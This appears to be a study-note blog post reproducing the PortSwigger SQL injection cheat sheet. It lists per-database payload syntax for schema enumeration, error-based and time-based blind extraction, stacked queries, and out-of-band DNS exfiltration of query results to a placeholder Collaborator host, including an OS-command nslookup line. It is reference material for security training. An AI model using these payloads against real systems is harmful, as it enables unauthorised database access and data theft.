---
title: "SQL Injection Cheat Sheet (Quick Reference)"
date: 2026-02-06 09:12:00 +0700
categories: [BSCP, SQL Injection]
tags: [portswigger, cheat-sheet, sql-injection]
toc: true
---

Reference syntax for common tasks when performing SQL injection attacks.

---

## String concatenation

| DBMS | Syntax |
|------|--------|
| Oracle | `'foo'||'bar'` |
| Microsoft | `'foo'+'bar'` |
| PostgreSQL | `'foo'||'bar'` |
| MySQL | `'foo' 'bar'` (space between) |
| MySQL | `CONCAT('foo','bar')` |

---

## Substring

Extract part of a string (1-based offset). Example returns `ba`:

| DBMS | Syntax |
|------|--------|
| Oracle | `SUBSTR('foobar', 4, 2)` |
| Microsoft | `SUBSTRING('foobar', 4, 2)` |
| PostgreSQL | `SUBSTRING('foobar', 4, 2)` |
| MySQL | `SUBSTRING('foobar', 4, 2)` |

---

## Comments

Truncate the rest of the query.

| DBMS | Syntax |
|------|--------|
| Oracle | `--comment` |
| Microsoft | `--comment` or `/*comment*/` |
| PostgreSQL | `--comment` or `/*comment*/` |
| MySQL | `#comment` or `-- comment` (space after `--`) or `/*comment*/` |

---

## Database version

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT banner FROM v$version` |
| Oracle | `SELECT version FROM v$instance` |
| Microsoft | `SELECT @@version` |
| PostgreSQL | `SELECT version()` |
| MySQL | `SELECT @@version` |

---

## Database contents

### List tables

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT * FROM all_tables` |
| Microsoft | `SELECT * FROM information_schema.tables` |
| PostgreSQL | `SELECT * FROM information_schema.tables` |
| MySQL | `SELECT * FROM information_schema.tables` |

### List columns for a table

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'` |
| Microsoft | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| PostgreSQL | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| MySQL | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |

---

## Conditional errors

Trigger an error when a boolean condition is true.

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` |
| Microsoft | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END` |
| PostgreSQL | `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)` |
| MySQL | `SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')` |

---

## Extracting data via visible error messages

Leak data through error messages.

| DBMS | Example |
|------|---------|
| Microsoft | `SELECT 'foo' WHERE 1 = (SELECT 'secret')` → Conversion failed... |
| PostgreSQL | `SELECT CAST((SELECT password FROM users LIMIT 1) AS int)` → invalid input syntax... |
| MySQL | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))` → XPATH syntax error... |

---

## Batched (stacked) queries

Execute multiple queries in succession. Results of later queries are not returned; mainly used for blind scenarios (DNS, conditional error, time delay).

| DBMS | Syntax |
|------|--------|
| Oracle | Not supported |
| Microsoft | `QUERY-1; QUERY-2` or `QUERY-1 QUERY-2` |
| PostgreSQL | `QUERY-1; QUERY-2` |
| MySQL | `QUERY-1; QUERY-2` (limited support, depends on API) |

---

## Time delays

Unconditional delay (e.g. 10 seconds).

| DBMS | Syntax |
|------|--------|
| Oracle | `dbms_pipe.receive_message(('a'),10)` |
| Microsoft | `WAITFOR DELAY '0:0:10'` |
| PostgreSQL | `SELECT pg_sleep(10)` |
| MySQL | `SELECT SLEEP(10)` |

---

## Conditional time delays

Delay only when a boolean condition is true.

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` |
| Microsoft | `IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'` |
| PostgreSQL | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END` |
| MySQL | `SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')` |

---

## DNS lookup

Cause a DNS lookup to an external domain (use Burp Collaborator subdomain).

| DBMS | Syntax |
|------|--------|
| Oracle | XXE-based (patched): `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual` |
| Oracle | Patched: `SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` (elevated privileges) |
| Microsoft | `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'` |
| PostgreSQL | `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'` |
| MySQL | Windows: `LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')` or `SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\\a'` |

---

## DNS lookup with data exfiltration

Exfiltrate query results via DNS subdomain.

| DBMS | Syntax |
|------|--------|
| Oracle | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual` |
| Microsoft | `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree \"//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a\"')` |
| PostgreSQL | Create function using `copy ... to program 'nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN'` |
| MySQL | Windows: `SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\\a'` |

---

## Oracle-specific notes

- Every `SELECT` needs a `FROM` clause. Use `FROM dual` when not querying a real table.
- `v$version` and `v$instance` contain version information.

---

## References

- [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
